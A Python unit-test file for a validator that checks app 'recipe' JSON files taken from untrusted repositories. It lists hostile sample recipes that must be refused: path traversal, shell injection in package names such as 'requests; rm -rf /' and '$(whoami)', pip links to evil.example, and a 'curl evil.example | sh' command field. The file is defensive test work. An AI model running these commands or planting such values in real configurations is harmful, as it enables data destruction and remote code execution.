"""The recipe rules (Stage 4). A recipe comes from a stranger's repo, so most of this is
about refusing hostile ones.

    .venv\\Scripts\\python -m unittest tests.test_recipe -v
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).parent
sys.path[:0] = [str(HERE.parent), str(HERE)]

import check  # noqa: E402
import inspect_repo  # noqa: E402
import recipe  # noqa: E402
from temp_folder import setUpModule  # noqa: E402,F401

GOOD = {"version": 1, "kind": "streamlit", "python": "3.12", "entry": "app.py",
        "extra_packages": ["PyYAML"], "keys": ["GEMINI_API_KEY"]}


def make_folder(data=None, files=("app.py", "src/main.py"), raw: bytes | None = None) -> Path:
    # A parent folder first, so "../outside.py" really exists and must still be refused.
    parent = Path(tempfile.mkdtemp(prefix="rb-recipe-"))
    (parent / "outside.py").write_text("x = 1\n")
    root = parent / "repo"
    root.mkdir()
    for name in files:
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text("x = 1\n")
    if raw is not None:
        (root / "repo-builder.json").write_bytes(raw)
    elif data is not None:
        (root / "repo-builder.json").write_text(json.dumps(data), encoding="utf-8")
    return root


def without(field):
    return {k: v for k, v in GOOD.items() if k != field}


HOSTILE = {
    # path traversal and places outside the repo
    "parent folder": {**GOOD, "entry": "../outside.py"},
    "parent folder in middle": {**GOOD, "entry": "src/../../outside.py"},
    "backslash parent": {**GOOD, "entry": "..\\outside.py"},
    "absolute unix": {**GOOD, "entry": "/etc/passwd.py"},
    "absolute windows": {**GOOD, "entry": "C:/Windows/evil.py"},
    "drive relative": {**GOOD, "entry": "C:app.py"},
    "network share": {**GOOD, "entry": "\\\\server\\share\\app.py"},
    "not python": {**GOOD, "entry": "requirements.txt"},
    "missing file": {**GOOD, "entry": "nope.py"},
    "folder": {**GOOD, "entry": "src"},
    "looks like an option": {**GOOD, "entry": "--server.py"},
    "newline": {**GOOD, "entry": "app.py\n.py"},
    "nul byte": {**GOOD, "entry": "app\x00.py"},
    "not text": {**GOOD, "entry": ["app.py"]},
    "no entry": without("entry"),
    # shell characters and pip tricks in package names
    "semicolon": {**GOOD, "extra_packages": ["requests; rm -rf /"]},
    "and": {**GOOD, "extra_packages": ["requests&&calc"]},
    "subshell": {**GOOD, "extra_packages": ["$(whoami)"]},
    "backtick": {**GOOD, "extra_packages": ["`id`"]},
    "pipe": {**GOOD, "extra_packages": ["a|b"]},
    "redirect": {**GOOD, "extra_packages": ["a>/tmp/x"]},
    "newline package": {**GOOD, "extra_packages": ["requests\n"]},
    "space": {**GOOD, "extra_packages": ["requests flask"]},
    "pip option": {**GOOD, "extra_packages": ["--index-url=http://evil.example"]},
    "requirements option": {**GOOD, "extra_packages": ["-rother.txt"]},
    "git link": {**GOOD, "extra_packages": ["git+https://evil.example/x"]},
    "direct link": {**GOOD, "extra_packages": ["x @ https://evil.example/x.tar.gz"]},
    "local folder": {**GOOD, "extra_packages": ["./evil"]},
    "local wheel": {**GOOD, "extra_packages": ["evil-1.0-py3-none-any.whl"]},
    "number package": {**GOOD, "extra_packages": [5]},
    "packages not a list": {**GOOD, "extra_packages": "requests"},
    "too many packages": {**GOOD, "extra_packages": ["a"] * 101},
    # keys are names only
    "key with value": {**GOOD, "keys": ["API_KEY=abc123"]},
    "key with dash": {**GOOD, "keys": ["sk-abc123"]},
    "key object": {**GOOD, "keys": [{"API_KEY": "abc"}]},
    "keys object": {**GOOD, "keys": {"API_KEY": "abc"}},
    "system key": {**GOOD, "keys": ["USERPROFILE"]},
    "docker key": {**GOOD, "keys": ["DOCKER_HOST"]},
    # everything else
    "unknown kind": {**GOOD, "kind": "django"},
    "no kind": without("kind"),
    "cmd field": {**GOOD, "cmd": "curl evil.example | sh"},
    "start field": {**GOOD, "start": ["python", "evil.py"]},
    "version 2": {**GOOD, "version": 2},
    "version true": {**GOOD, "version": True},
    "version text": {**GOOD, "version": "1"},
    "no version": without("version"),
    "python 3.11": {**GOOD, "python": "3.11"},
    "python number": {**GOOD, "python": 3.12},
    "app on streamlit": {**GOOD, "app": "app"},
    "flask without app": {**GOOD, "kind": "flask"},
    "app not identifier": {**GOOD, "kind": "flask", "app": "app:run()"},
    "app keyword": {**GOOD, "kind": "fastapi", "app": "class"},
    "app option": {**GOOD, "kind": "fastapi", "app": "--reload"},
    "dotted module": {**GOOD, "kind": "flask", "app": "app", "entry": "my.app.py"},
    "not an object": ["streamlit"],
}


class HostileRecipes(unittest.TestCase):
    def test_every_hostile_recipe_is_refused(self):
        for label, data in HOSTILE.items():
            with self.subTest(label):
                root = make_folder(data, files=("app.py", "src/main.py", "my.app.py",
                                                "requirements.txt"))
                with self.assertRaises(recipe.RecipeError):
                    recipe.load(root)
                with self.assertRaises(recipe.RecipeError):
                    recipe.validate(data, root)

    def test_check_py_refuses_them_without_running_anything(self):
        nothing = mock.Mock(side_effect=AssertionError("check.py started a process"))
        with mock.patch.object(subprocess, "Popen", nothing), \
                mock.patch.object(subprocess, "call", nothing), mock.patch("builtins.print"):
            for label, data in HOSTILE.items():
                with self.subTest(label):
                    self.assertEqual(check.main([str(make_folder(data))]), 1)

    def test_entry_link_pointing_outside(self):
        root = make_folder(files=())
        outside = root.parent / "elsewhere"
        outside.mkdir()
        (outside / "app.py").write_text("x = 1\n")
        link = root / "src"
        if os.name == "nt":
            import _winapi  # a folder junction needs no administrator rights
            _winapi.CreateJunction(str(outside), str(link))
        else:
            link.symlink_to(outside, target_is_directory=True)
        with self.assertRaisesRegex(recipe.RecipeError, "outside"):
            recipe.validate({**GOOD, "entry": "src/app.py"}, root)

    def test_entry_file_symlink_pointing_outside(self):
        root = make_folder(files=())
        try:
            (root / "app.py").symlink_to(root.parent / "outside.py")
        except OSError:
            self.skipTest("this computer doesn't allow creating file symlinks")
        with self.assertRaisesRegex(recipe.RecipeError, "outside"):
            recipe.validate(GOOD, root)


class AgreesWithRunner(unittest.TestCase):
    def test_every_name_runner_reserves_is_refused_here_too(self):
        try:
            import runner
        except ImportError:
            self.skipTest("runner.py (Stage 2) isn't here yet")
        for name in getattr(runner, "_RESERVED_KEYS", ()):
            self.assertFalse(check.is_key_name(name), name)


class BadFiles(unittest.TestCase):
    def assert_refused(self, raw: bytes):
        with self.assertRaises(recipe.RecipeError):
            recipe.load(make_folder(raw=raw))

    def test_bad_json(self):
        self.assert_refused(b"{ version: 1 }")

    def test_utf16(self):
        self.assert_refused(json.dumps(GOOD).encode("utf-16"))

    def test_deeply_nested(self):
        self.assert_refused(b"[" * 50_000)

    def test_too_big(self):
        self.assert_refused(json.dumps(GOOD).encode() + b" " * 70_000)

    def test_same_field_twice(self):
        text = json.dumps(GOOD)[:-1] + ', "entry": "src/main.py"}'
        self.assert_refused(text.encode())

    def test_folder_instead_of_file(self):
        root = make_folder()
        (root / "repo-builder.json").mkdir()
        with self.assertRaises(recipe.RecipeError):
            recipe.load(root)


class GoodRecipes(unittest.TestCase):
    def test_no_recipe_is_none(self):
        self.assertIsNone(recipe.load(make_folder()))

    def test_load(self):
        self.assertEqual(recipe.load(make_folder(GOOD)), GOOD)

    def test_byte_order_mark(self):  # Windows editors often add one
        root = make_folder(raw=b"\xef\xbb\xbf" + json.dumps(GOOD).encode())
        self.assertEqual(recipe.load(root), GOOD)

    def test_lists_are_optional(self):
        data = {"version": 1, "kind": "flask", "python": "3.12", "entry": "src/main.py",
                "app": "web"}
        self.assertEqual(recipe.load(make_folder(data)),
                         {**data, "extra_packages": [], "keys": []})

    def test_version_limits(self):
        specs = ["pandas==2.2.*", "numpy>=1.26,<3", "a~=1.4", "torch==2.0+cpu", "x!=1.0", "Pillow"]
        self.assertEqual(recipe.validate({**GOOD, "extra_packages": specs}, make_folder())
                         ["extra_packages"], specs)

    def test_save_then_load(self):
        root = make_folder()
        path = recipe.save(GOOD, root)
        self.assertEqual(path, root / "repo-builder.json")
        self.assertEqual(recipe.load(root), GOOD)
        self.assertNotIn(b"\r", path.read_bytes())

    def test_save_refuses_bad_recipe(self):
        root = make_folder()
        with self.assertRaises(recipe.RecipeError):
            recipe.save({**GOOD, "entry": "../outside.py"}, root)
        self.assertFalse((root / "repo-builder.json").exists())

    def test_demo_fixed_recipe(self):
        self.assertEqual(recipe.load(HERE / "demo-fixed")["kind"], "streamlit")


class FromInspection(unittest.TestCase):
    def test_demo_fixed_matches_the_handwritten_recipe(self):
        made = recipe.from_inspection(inspect_repo.inspect_folder(HERE / "demo-fixed"))
        self.assertEqual(made, recipe.load(HERE / "demo-fixed"))

    def test_demo_broken_gets_the_missing_package_once(self):
        made = recipe.from_inspection(inspect_repo.inspect_folder(HERE / "demo-broken"),
                                      ["pyyaml", "requests"])
        self.assertEqual(made["extra_packages"], ["PyYAML", "requests"])

    def test_version_from_a_rebuild_wins(self):
        result = {"supported": True, "kind": "flask", "entry": "app.py", "app": "web",
                  "extra_packages": ["flask"], "keys": ["API_KEY", "api-key", "HOME"]}
        made = recipe.from_inspection(result, ["Flask==3.1.0"])
        self.assertEqual(made["extra_packages"], ["Flask==3.1.0"])
        self.assertEqual((made["app"], made["keys"]), ("web", ["API_KEY"]))

    def test_unsupported_project(self):
        with self.assertRaises(recipe.RecipeError):
            recipe.from_inspection({"supported": False, "problems": []})
        with self.assertRaisesRegex(recipe.RecipeError, "database"):
            recipe.from_inspection({"supported": True, "problems": [
                {"type": "unsupported", "message": "needs a database"}]})

    def test_bad_added_package(self):
        result = {"supported": True, "kind": "streamlit", "entry": "app.py"}
        with self.assertRaises(recipe.RecipeError):
            recipe.from_inspection(result, ["x; calc"])


if __name__ == "__main__":
    unittest.main()
